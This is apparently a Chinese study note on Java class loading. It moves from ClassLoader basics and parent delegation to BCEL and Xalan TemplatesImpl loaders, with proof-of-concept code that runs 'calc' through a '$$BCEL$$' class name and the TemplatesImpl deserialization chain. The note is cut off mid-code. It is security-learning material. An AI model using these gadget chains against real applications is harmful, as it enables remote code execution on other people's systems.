---
title: "类加载机制"
slug: yomewmqg4p2rh0yy
doc_id: 257526726
category: "运行时安全"
path: "运行时安全 / JVM"
created: 2026-02-23 01:14
updated: 2026-07-13 13:30
words: 23616
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/yomewmqg4p2rh0yy
---
## ClassLoader（类加载机制）
Java是一个依赖于JVM（java虚拟机）实现跨平台的开发语言。Java程序在运行前需要先编译成class文件，Java类初始化的时候后调用ClassLoader加载类字节码。ClassLoader会调用JVM的native方法来定义一个Class实例

### Java类
Java是编译型语言，我们编写的java文件需要编译成class文件后才能够被JVM运行

```plain
package moon5.fun.sec.classloder;

public class TestHelloWorld {
    
    public String helloWorld() {
        return "Hello World!";
    }
    
}
```

编译：javac   java文件名

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770773975989-9a129f67-ff75-4cf9-9d05-910b6a2054ea.png)

我们可以通过JDK自带的 javap 命令反汇编class文件对应的java类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770774132143-f353ad4d-3d55-4433-a5da-195146570771.png)



### 类加载器
---

虚拟机设计团队把类加载阶段中的“通过一个类的全限定名来获取此类的二进制字节流”这个动作放到 Java 虚拟机外部去实现，以便让应用程序自己决定如何去获取所需要的类。实现这个动作的代码模块称为“类加载器”。  



一切的Java类都必须经过JVM加载后才能运行，而ClassLoader的主要作用就是Java类文件的加载。

**<font style="color:rgb(31, 35, 40);">启动类加载器(Bootstrap ClassLoader):</font>**

<font style="color:rgb(31, 35, 40);">这个类加载器负责将\lib目录下的类库加载到虚拟机内存中,用来加载java的核心库,此类加载器并不继承于java.lang.ClassLoader,不能被java程序直接调用,代码是使用C++编写的.是虚拟机自身的一部分.</font>

**<font style="color:rgb(31, 35, 40);">扩展类加载器(Extendsion ClassLoader):</font>**

<font style="color:rgb(31, 35, 40);">这个类加载器负责加载\lib\ext目录下的类库,用来加载java的扩展库,开发者可以直接使用这个类加载器.</font>

**<font style="color:rgb(31, 35, 40);">应用程序类加载器(Application ClassLoader):</font>**

<font style="color:rgb(31, 35, 40);">这个类加载器负责加载用户类路径(CLASSPATH)下的类库,一般我们编写的java类都是由这个类加载器加载,这个类加载器是CLassLoader中的getSystemClassLoader()方法的返回值,所以也称为系统类加载器.一般情况下这就是系统默认的类加载器.</font>

<font style="color:rgb(31, 35, 40);">除此之外,我们还可以加入自己定义的类加载器,以满足特殊的需求,需要继承java.lang.ClassLoader类.</font>

<font style="color:rgb(31, 35, 40);"></font>

要注意，我们在尝试获取被Bootstrap ClassLoader类加载器加载的类（基本类）的CLassLoader时候都会返回null

```plain
public class ClassloderTest {
    public static void main(String[] args) throws Exception{
        System.out.println(int.class.getClassLoader());
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770794599265-9e727421-684b-400f-ac06-e110caa8e708.png)

---

**类加载器核心方法**

1. `<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">loadClass</font>`<font style="color:rgb(31, 35, 40);">（加载指定的Java类）</font>
2. `<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">findClass</font>`<font style="color:rgb(31, 35, 40);">（查找指定的Java类）</font>
3. `<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">findLoadedClass</font>`<font style="color:rgb(31, 35, 40);">（查找JVM已经加载过的类）</font>
4. `<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">defineClass</font>`<font style="color:rgb(31, 35, 40);">（定义一个Java类）</font>
5. `<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">resolveClass</font>`<font style="color:rgb(31, 35, 40);">（链接指定的Java类）</font>

---

#### CLassLoader类加载流程
`<font style="background-color:rgb(247, 247, 247);">ClassLoader</font>`<font style="color:rgb(51, 51, 51);">加载</font>`<font style="background-color:rgb(247, 247, 247);">com.anbai.sec.classloader.TestHelloWorld</font>`<font style="color:rgb(51, 51, 51);">类</font>`<font style="background-color:rgb(247, 247, 247);">loadClass</font>`<font style="color:rgb(51, 51, 51);">重要流程如下：</font>

1. `<font style="background-color:rgb(247, 247, 247);">ClassLoader</font>`<font style="color:rgb(51, 51, 51);">会调用</font>`<font style="background-color:rgb(247, 247, 247);">public Class<?> loadClass(String name)</font>`<font style="color:rgb(51, 51, 51);">方法加载</font>`<font style="background-color:rgb(247, 247, 247);">com.anbai.sec.classloader.TestHelloWorld</font>`<font style="color:rgb(51, 51, 51);">类。</font>
2. <font style="color:rgb(51, 51, 51);">调用</font>`<font style="background-color:rgb(247, 247, 247);">findLoadedClass</font>`<font style="color:rgb(51, 51, 51);">方法检查</font>`<font style="background-color:rgb(247, 247, 247);">TestHelloWorld</font>`<font style="color:rgb(51, 51, 51);">类是否已经初始化，如果JVM已初始化过该类则直接返回类对象。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770777954685-e9f226ff-c26e-481e-957d-446be67b2497.png)

3. <font style="color:rgb(51, 51, 51);">如果创建当前</font>`<font style="background-color:rgb(247, 247, 247);">ClassLoader</font>`<font style="color:rgb(51, 51, 51);">时传入了父类加载器（</font>`<font style="background-color:rgb(247, 247, 247);">new ClassLoader(父类加载器)</font>`<font style="color:rgb(51, 51, 51);">）就使用父类加载器加载</font>`<font style="background-color:rgb(247, 247, 247);">TestHelloWorld</font>`<font style="color:rgb(51, 51, 51);">类，否则使用JVM的</font>`<font style="background-color:rgb(247, 247, 247);">Bootstrap ClassLoader</font>`<font style="color:rgb(51, 51, 51);">加载。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770778034505-e9f4f41c-3ae5-465c-8eb0-f6c94b5394fb.png)

4. <font style="color:rgb(51, 51, 51);">如果上一步无法加载</font>`<font style="background-color:rgb(247, 247, 247);">TestHelloWorld</font>`<font style="color:rgb(51, 51, 51);">类，那么调用自身的</font>`<font style="background-color:rgb(247, 247, 247);">findClass</font>`<font style="color:rgb(51, 51, 51);">方法尝试加载</font>`<font style="background-color:rgb(247, 247, 247);">TestHelloWorld</font>`<font style="color:rgb(51, 51, 51);">类。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770778084035-2fd4b0da-2380-4b1c-ae86-633c7ed5b1de.png)

5. <font style="color:rgb(51, 51, 51);">如果当前的</font>`<font style="background-color:rgb(247, 247, 247);">ClassLoader</font>`<font style="color:rgb(51, 51, 51);">没有重写了</font>`<font style="background-color:rgb(247, 247, 247);">findClass</font>`<font style="color:rgb(51, 51, 51);">方法，那么直接返回类加载失败异常。如果当前类重写了</font>`<font style="background-color:rgb(247, 247, 247);">findClass</font>`<font style="color:rgb(51, 51, 51);">方法并通过传入的</font>`<font style="background-color:rgb(247, 247, 247);">com.anbai.sec.classloader.TestHelloWorld</font>`<font style="color:rgb(51, 51, 51);">类名找到了对应的类字节码，那么应该调用</font>`<font style="background-color:rgb(247, 247, 247);">defineClass</font>`<font style="color:rgb(51, 51, 51);">方法去JVM中注册该类。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770778307329-3181e7fd-27f1-4ab7-9776-cebf67593cd0.png)

6. <font style="color:rgb(51, 51, 51);">如果调用loadClass的时候传入的</font>`<font style="background-color:rgb(247, 247, 247);">resolve</font>`<font style="color:rgb(51, 51, 51);">参数为true，那么还需要调用</font>`<font style="background-color:rgb(247, 247, 247);">resolveClass</font>`<font style="color:rgb(51, 51, 51);">方法链接类，默认为false。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770778239659-9f9658ee-8e1f-43e0-a4ad-30e4ca41ebcb.png)

7. <font style="color:rgb(51, 51, 51);">返回一个被JVM加载后的</font>`<font style="background-color:rgb(247, 247, 247);">java.lang.Class</font>`<font style="color:rgb(51, 51, 51);">类对象。</font>

---

#### 类的唯一性
<font style="color:rgb(31, 35, 40);">类加载器虽然只用于实现类的加载动作，但是对于任意一个类，都需要由加载它的类加载器和这个类本身共同确立其在Java虚拟机中的</font>**<font style="color:rgb(31, 35, 40);">唯一性</font>**<font style="color:rgb(31, 35, 40);">。通俗的说，JVM中两个类是否“相等”，首先就必须是同一个类加载器加载的，否则，即使这两个类来源于同一个Class文件，被同一个虚拟机加载，只要类加载器不同，那么这两个类必定是不相等的。</font>

<font style="color:rgb(31, 35, 40);">这里的“相等”，包括代表类的Class对象的equals()方法、isAssignableFrom()方法、isInstance()方法的返回结果，也包括使用instanceof关键字做对象所属关系判定等情况。</font>

<font style="color:rgb(31, 35, 40);">以下代码说明了不同的类加载器对instanceof关键字运算的结果的影响。</font>

---

#### 双亲委派模型
双亲委派模型其实就是一种类加载器的层次关系。该模型要求除了顶层的启动类加载器外，其他的类加载器都要有自己的父类加载器

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770779509932-c8dda0c6-c76e-43b8-9d53-9547f408ed1c.png)

1. **工作过程**
2. 一个AppClassLoader查找资源时，先看看缓存是否有，缓存有从缓存中获取，否则委托给父加载器。
3. 递归，重复第1部的操作。
4. 如果ExtClassLoader也没有加载过，则由BootstrapClassLoader出面，它首先查找缓存，如果没有找到的话，就去找自己的规定的路径下，也就是sun.mic.boot.class下面的路径。找到就返回，没有找到，让子加载器自己去找。
5. BootstrapClassLoader如果没有查找成功，则ExtClassLoader自己在java.ext.dirs路径中去查找，查找成功就返回，查找不成功，再向下让子加载器找。
6. ExtClassLoader查找不成功，AppClassLoader就自己查找，在java.class.path路径下查找。找到就返回。如果没有找到就让子类找，如果没有子类会怎么样？抛出各种异常。

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770794166670-4e67434f-8ed2-40c9-94e3-0793ec10ec24.png)

7. **好处**
+ 使得 Java 类随着它的类加载器一起具有一种带有优先级的层次关系，从而使得基础类得到统一。 例如 java.lang.Object 存放在 rt.jar 中，如果编写另外一个 java.lang.Object 并放到 ClassPath 中，程序可以编译通过。由于双亲委派模型的存在，所以在 rt.jar 中的 Object 比在 ClassPath 中的 Object 优先级更高，这是因为 rt.jar 中的 Object 使用的是启动类加载器，而 ClassPath 中的 Object 使用的是应用程序类加载器。rt.jar 中的 Object 优先级更高，那么程序中所有的 Object 都是这个 Object。<font style="color:rgb(31, 35, 40);">因此，如果开发者尝试编写一个与rt.jar类库中重名的Java类，可以正常编译，但是永远无法被加载运行。</font>
+ 避免了多份同样字节码的加载，内存是宝贵的，没必要保存相同的两份 Class 对象，例如 System.out.println() ，实际我们需要一个 System 的 Class 对象，并且只需要一份，如果不使用委托机制，而是自己加载自己的，那么类 A 打印的时候就会加载一份 System 字节码，类 B 打印的时候又会加载一份 System 字节码。而使用委托机制就可以有效的避免这个问题。

****

8. **实现**

双亲委派模型对于保证 Java 程序的稳定运作很重要，但它的实现却非常的简单，实现双亲委派的代码都集中在 java.lang.ClassLoader 的 loadClass() 方法中。如下所示

```plain
  protected Class<?> loadClass(String name, boolean resolve)
      throws ClassNotFoundException
  {
      synchronized (getClassLoadingLock(name)) {
          // First, check if the class has already been loaded
          Class<?> c = findLoadedClass(name);
          if (c == null) {
              long t0 = System.nanoTime();
              try {
                  if (parent != null) {
                      c = parent.loadClass(name, false);
                  } else {
                      c = findBootstrapClassOrNull(name);
                  }
              } catch (ClassNotFoundException e) {
                  // ClassNotFoundException thrown if class not found
                  // from the non-null parent class loader
              }

              if (c == null) {
                  // If still not found, then invoke findClass in order
                  // to find the class.
                  long t1 = System.nanoTime();
                  c = findClass(name);

                  // this is the defining class loader; record the stats
                  sun.misc.PerfCounter.getParentDelegationTime().addTime(t1 - t0);
                  sun.misc.PerfCounter.getFindClassTime().addElapsedTimeFrom(t1);
                  sun.misc.PerfCounter.getFindClasses().increment();
              }
          }
          if (resolve) {
              resolveClass(c);
          }
          return c;
      }
  }
```

```plain
public class ClassloderTest {

    public static void main(String[] args) throws Exception{
        System.out.println(ClassloderTest.class.getClassLoader());
        System.out.println(ClassloderTest.class.getClassLoader().getParent());
        System.out.println(ClassloderTest.class.getClassLoader().getParent().getParent());
    }

}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770794470022-dbb44362-26af-459d-a9d8-73ceff67d27a.png)

#### 自定义类加载器
<font style="color:rgb(31, 35, 40);">若要实现自定义类加载器，只需要继承java.lang.ClassLoader 类，并且重写其findClass()方法即可。java.lang.ClassLoader 类的基本职责就是根据一个指定的类的名称，找到或者生成其对应的字节代码，然后从这些字节代码中定义出一个 Java 类，即 java.lang.Class 类的一个实例。除此之外，ClassLoader 还负责加载 Java 应用所需的资源，如图像文件和配置文件等</font>



**自定义步骤**

1. 编写一个类继承自CLassLoader类
2. 复写findClass方法
3. 在findClass方法中调用defineClass方法



**示例1：通过自定义类加载器加载****TestHelloWorld类的字节码****，再通过反射调用其中的helloWorld方法**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1770797449613-5c6e03b6-b0a9-4340-82fd-ad6b22fb6ef1.png)

```plain
public class ClassloderTest {
    public static void main(String[] args) throws Exception{

        HelloClassloader loader = new HelloClassloader();
        Class<?> aClass = loader.loadClass("moon5.fun.sec.classloder.TestHelloWorld");
        Object o = aClass.newInstance();
        Method helloWorld = aClass.getDeclaredMethod("helloWorld");
        String hello = (String) helloWorld.invoke(o, null);
        System.out.println(hello);

    }
}

class HelloClassloader extends ClassLoader {
    //定义类全限定名
    public static String testClassName = "moon5.fun.sec.classloder.TestHelloWorld";
    //类的字节码
    public byte[] testClassBytes = new byte[]{-54, -2, -70, -66, 0, 0, 0, 52, 0, 20, 10, 0, 4, 0, 16, 8, 0, 17, 7, 0, 18, 7, 0, 19, 1, 0, 6, 60, 105, 110, 105, 116, 62, 1, 0, 3, 40, 41, 86, 1, 0, 4, 67, 111, 100, 101, 1, 0, 15, 76, 105, 110, 101, 78, 117, 109, 98, 101, 114, 84, 97, 98, 108, 101, 1, 0, 18, 76, 111, 99, 97, 108, 86, 97, 114, 105, 97, 98, 108, 101, 84, 97, 98, 108, 101, 1, 0, 4, 116, 104, 105, 115, 1, 0, 41, 76, 109, 111, 111, 110, 53, 47, 102, 117, 110, 47, 115, 101, 99, 47, 99, 108, 97, 115, 115, 108, 111, 100, 101, 114, 47, 84, 101, 115, 116, 72, 101, 108, 108, 111, 87, 111, 114, 108, 100, 59, 1, 0, 10, 104, 101, 108, 108, 111, 87, 111, 114, 108, 100, 1, 0, 20, 40, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 1, 0, 10, 83, 111, 117, 114, 99, 101, 70, 105, 108, 101, 1, 0, 19, 84, 101, 115, 116, 72, 101, 108, 108, 111, 87, 111, 114, 108, 100, 46, 106, 97, 118, 97, 12, 0, 5, 0, 6, 1, 0, 12, 72, 101, 108, 108, 111, 32, 87, 111, 114, 108, 100, 33, 1, 0, 39, 109, 111, 111, 110, 53, 47, 102, 117, 110, 47, 115, 101, 99, 47, 99, 108, 97, 115, 115, 108, 111, 100, 101, 114, 47, 84, 101, 115, 116, 72, 101, 108, 108, 111, 87, 111, 114, 108, 100, 1, 0, 16, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 0, 33, 0, 3, 0, 4, 0, 0, 0, 0, 0, 2, 0, 1, 0, 5, 0, 6, 0, 1, 0, 7, 0, 0, 0, 47, 0, 1, 0, 1, 0, 0, 0, 5, 42, -73, 0, 1, -79, 0, 0, 0, 2, 0, 8, 0, 0, 0, 6, 0, 1, 0, 0, 0, 3, 0, 9, 0, 0, 0, 12, 0, 1, 0, 0, 0, 5, 0, 10, 0, 11, 0, 0, 0, 1, 0, 12, 0, 13, 0, 1, 0, 7, 0, 0, 0, 45, 0, 1, 0, 1, 0, 0, 0, 3, 18, 2, -80, 0, 0, 0, 2, 0, 8, 0, 0, 0, 6, 0, 1, 0, 0, 0, 6, 0, 9, 0, 0, 0, 12, 0, 1, 0, 0, 0, 3, 0, 10, 0, 11, 0, 0, 0, 1, 0, 14, 0, 0, 0, 2, 0, 15};

    @Override
    protected Class<?> findClass(String name) throws ClassNotFoundException {

        if (name.equals(testClassName)) {
            return defineClass(testClassName,testClassBytes,0,testClassBytes.length);
        }

        return super.findClass(name);
    }
}
```

**示例2：编写一个自定义CLassLoader，默认加载自定义路径下的jar包和资源**



---

### <font style="color:rgb(31, 35, 40);">Java类动态加载方式</font>
<font style="color:rgb(31, 35, 40);">Java类加载方式分为</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">显式</font>`<font style="color:rgb(31, 35, 40);">和</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">隐式</font>`<font style="color:rgb(31, 35, 40);">,</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">显式</font>`<font style="color:rgb(31, 35, 40);">即我们通常使用</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">Java反射</font>`<font style="color:rgb(31, 35, 40);">或者</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">ClassLoader</font>`<font style="color:rgb(31, 35, 40);">来动态加载一个类对象，而</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">隐式</font>`<font style="color:rgb(31, 35, 40);">指的是</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">类名.方法名()</font>`<font style="color:rgb(31, 35, 40);">或</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">new</font>`<font style="color:rgb(31, 35, 40);">类实例。</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">显式</font>`<font style="color:rgb(31, 35, 40);">类加载方式也可以理解为类动态加载，我们可以自定义类加载器去加载任意的类。</font>

**<font style="color:rgb(31, 35, 40);">常用的类动态加载方式：</font>**

```plain
//反射加载
Class.forName("moon5.fun.sec.classloder.Test1");
//ClassLoader加载
ClassloderTest.class.getClassLoader().loadClass("moon5.fun.sec.classloder.Test1");
```

通过类加载器加载不会触发类的初始化

---

### URLClassloader
`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">URLClassLoader</font>`<font style="color:rgb(51, 51, 51);">继承了</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">ClassLoader</font>`<font style="color:rgb(51, 51, 51);">，</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">URLClassLoader</font>`<font style="color:rgb(51, 51, 51);">提供了加载远程资源的能力，在写漏洞利用的</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">payload</font>`<font style="color:rgb(51, 51, 51);">或者</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">webshell</font>`<font style="color:rgb(51, 51, 51);">的时候我们可以使用这个特性来加载远程的jar来实现远程的类方法调用</font>



---

### BCEL ClassLoader
#### **简介**
[<font style="color:rgb(65, 131, 196);">BCEL</font>](https://commons.apache.org/proper/commons-bcel/)<font style="color:rgb(51, 51, 51);">（</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Apache Commons BCEL</font><font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">™</font>`<font style="color:rgb(51, 51, 51);">）是一个用于分析、创建和操纵Java类文件的工具库，Oracle JDK引用了BCEL库，不过修改了原包名</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">org.apache.bcel.util.ClassLoader</font>`<font style="color:rgb(51, 51, 51);">为</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">com.sun.org.apache.bcel.internal.util.ClassLoader</font>`<font style="color:rgb(51, 51, 51);">，BCEL的类加载器在解析类名时会对ClassName中有</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">$$BCEL$$</font>`<font style="color:rgb(51, 51, 51);">标识的类做特殊处理，该特性经常被用于编写各类攻击Payload。</font>

---

#### **<font style="color:rgb(51, 51, 51);">注意点</font>**
+ **<font style="color:rgb(51, 51, 51);">CLassLoader找不到</font>**

<font style="color:rgb(51, 51, 51);">com.sun.org.apache.bcel.internal.util.ClassLoader 是 </font>JDK 8 (1.8)<font style="color:rgb(51, 51, 51);"> 及之前版本中内置的一个</font>内部（Internal）类，建议采用jdk8u66版本

---

#### **工作原理**
**首先CLassLoader#loadClass()方法接收一个String类名并且判断类名中是否以****<font style="color:#DF2A3F;">BCEL</font>****开头，如果是则调用****<font style="color:#080808;background-color:#ffffff;">createClass方法</font>**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771660254308-b9db8eb0-e1f5-4fab-b04e-f51bb567d04c.png)

**这个方法截取类名中BCEL后面的字段继续decode，解码后进行一系列处理返回一个JavaClass**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771660446080-fcb198c4-0266-4d96-b1c4-c6a4fe6840c8.png)

**JavaClass加载完成后，如果不为空，就会调用defineClass方法进行动态类加载**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771660645812-647b0484-b0f4-49a9-83a2-936212445bf4.png)

#### **<font style="color:#080808;background-color:#ffffff;">演示</font>**
**<font style="color:rgb(77, 77, 77);">示例类</font>**

```plain
package moon5.fun.sec;

import java.io.IOException;

public class Calc {
    static {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }
}
```

**方法一**

**我们可以通过BCEL提供的**<font style="color:rgb(78, 161, 219) !important;">Repository</font><font style="color:rgb(77, 77, 77);"> 和Utility类来将Java class进行编码，</font><font style="color:rgb(78, 161, 219) !important;">Repository</font><font style="color:rgb(77, 77, 77);"> 用于将Java class转换成原生字节码，Utility用于将原生字节码转换成BCEL的字节码</font>

<font style="color:#DF2A3F;">但这种方法通常会因为环境问题导致Repository 找不到想要的类</font>

```plain
import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.sun.org.apache.bcel.internal.util.ClassLoader;


public class Test {

    public static void main(String[] args) throws Exception {

        JavaClass jc = Repository.lookupClass(Calc.class.getName());
        String code = Utility.encode(jc.getBytes(),true);
        System.out.println(code);
        new ClassLoader().loadClass("$$BCEL$$" + code).newInstance();

    }

}

```

**方法二**

用 ClassParser 配合 getResourceAsStream 直接读取class文件

```plain
JavaClass jc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "Calc").parse();
String className = "$$BCEL$$" + Utility.encode(jc.getBytes(), true);
System.out.println(className);
```

---

### Xalan ClassLoader
<font style="color:rgb(51, 51, 51);">Oracle JDK默认也引用了Xalan，同时修改了原包名</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">org.apache.xalan.xsltc.trax.TemplatesImpl</font>`<font style="color:rgb(51, 51, 51);">为</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl</font>`

<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Xalan可以通过调用</font>**<font style="color:#080808;background-color:#ffffff;">getTransletInstance</font>**<font style="color:#080808;background-color:#ffffff;">或</font>**<font style="color:#080808;background-color:#ffffff;">newTransformer</font>**<font style="color:#080808;background-color:#ffffff;">方法来传入类字节码并初始化，从而实现RCE</font>

<font style="color:#080808;background-color:#ffffff;"></font>

`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">TemplatesImpl</font>`<font style="color:rgb(51, 51, 51);">中有一个</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">_bytecodes</font>`<font style="color:rgb(51, 51, 51);">成员变量，用于存储类字节码，通过JSON反序列化的方式可以修改该变量值，但因为该成员变量没有可映射的get/set方法所以需要修改JSON库的虚拟化配置，比如Fastjson解析时必须启用</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Feature.SupportNonPublicField</font>`<font style="color:rgb(51, 51, 51);">、Jackson必须开启</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">JacksonPolymorphicDeserialization</font>`<font style="color:rgb(51, 51, 51);">（调用</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">mapper.enableDefaultTyping()</font>`<font style="color:rgb(51, 51, 51);">），所以利用条件相对较高。</font>

<font style="color:rgb(51, 51, 51);"></font>

#### <font style="color:rgb(51, 51, 51);">defineClass利用方式</font>
```plain
//rce类
public class Calc {
    public Calc() throws Exception {
        Runtime.getRuntime().exec("Calc");
    }
}
```

```plain
package moon5.fun.sec.fastJason.Xalan;

import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import moon5.fun.sec.Calc;

import java.lang.reflect.Method;
import java.util.Base64;

public class TestTemplatesimpl {

    public static void main(String[] args) throws Exception {

        JavaClass jc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "Calc").parse();
        String code = Base64.getEncoder().encodeToString(jc.getBytes());

        Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
        defineClass.setAccessible(true);
        byte[] decode = Base64.getDecoder().decode(code);
        //new一个新的类加载器，防止类加载冲突。类名传入null或者类全限定名
        Class invoke = (Class) defineClass.invoke(new ClassLoader() {}, null, decode, 0, decode.length);
        invoke.newInstance();

    }

}

```

#### <font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">TemplatesImpl链分析</font>
一般defineClass方法作用域是不开放的，很难利用到。但是，在<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">TemplatesImpl</font><font style="color:rgb(31, 35, 40);">#</font><font style="color:#080808;background-color:#ffffff;">defineTransletClasses中调用了defineClass</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771816275217-46d6b62c-38e4-4009-b7e7-f41e746d118b.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771816326882-4c5b2cbf-f7bd-4ea3-92bb-35f88552d239.png)

再往上，**<font style="color:#080808;background-color:#ffffff;">getTransletInstance</font>**<font style="color:#080808;background-color:#ffffff;">方法调用了defineTransletClasses</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771816460637-07e88812-50d8-46b7-88af-efd735d5e050.png)

再往上，可以看到**<font style="color:#080808;background-color:#ffffff;">newTransformer</font>**<font style="color:#080808;background-color:#ffffff;">是个public方法，可以直接在外部调用了</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771816591079-10908923-4877-464d-9aa1-2baeeb0cf6d7.png)

同时，调用了**<font style="color:#080808;background-color:#ffffff;">newTransformer</font>**<font style="color:#080808;background-color:#ffffff;">的</font>**<font style="color:#080808;background-color:#ffffff;">getOutputProperties</font>**<font style="color:#080808;background-color:#ffffff;">也是一个public方法，这两个方法都可以当做调用链的链头</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771816682231-4dda2d75-0cf4-41d9-8030-83d67bc4faa2.png)

因此，我们得到了完整的调用链

```plain
TemplatesImpl#newTransformer() ->
TemplatesImpl#getTransletInstance() ->
TemplatesImpl#defineTransletClasses() ->
TransletClassLoader#defineClass()

或者
TemplatesImpl#getOutputProperties() ->
TemplatesImpl#newTransformer() ->
TemplatesImpl#getTransletInstance() ->
TemplatesImpl#defineTransletClasses() ->
TransletClassLoader#defineClass()
```

#### RCE实现
调用链中总共需要四个成员变量，**_class，_bytecodes，_name，_tfactory**

<font style="color:rgb(31, 35, 40);">注意</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">_tfactory</font>`<font style="color:rgb(31, 35, 40);"> 必须为</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">TransformerFactoryImpl</font>`<font style="color:rgb(31, 35, 40);"> 对象，另外，</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">TemplatesImpl</font>`<font style="color:rgb(31, 35, 40);"> 中对加载的字节码是有一定要求的：这个字节码对应的类必须 是 </font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet </font>`<font style="color:rgb(31, 35, 40);">的子类，</font><font style="color:rgb(31, 35, 40);background-color:#D8DAD9;">_name</font><font style="color:rgb(31, 35, 40);">为非空字符串</font>

```plain
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;


public class Calc extends AbstractTranslet {
    public Calc() throws Exception {
        Runtime.getRuntime().exec("Calc");
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {
        
    }
}

```

```plain
package moon5.fun.sec.fastJason.Xalan;

import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import moon5.fun.sec.Calc;

import java.lang.reflect.Field;


public class TestTemplatesimpl {

    public static void main(String[] args) throws Exception {

        JavaClass jc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "Calc").parse();

        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj,"_class",null);
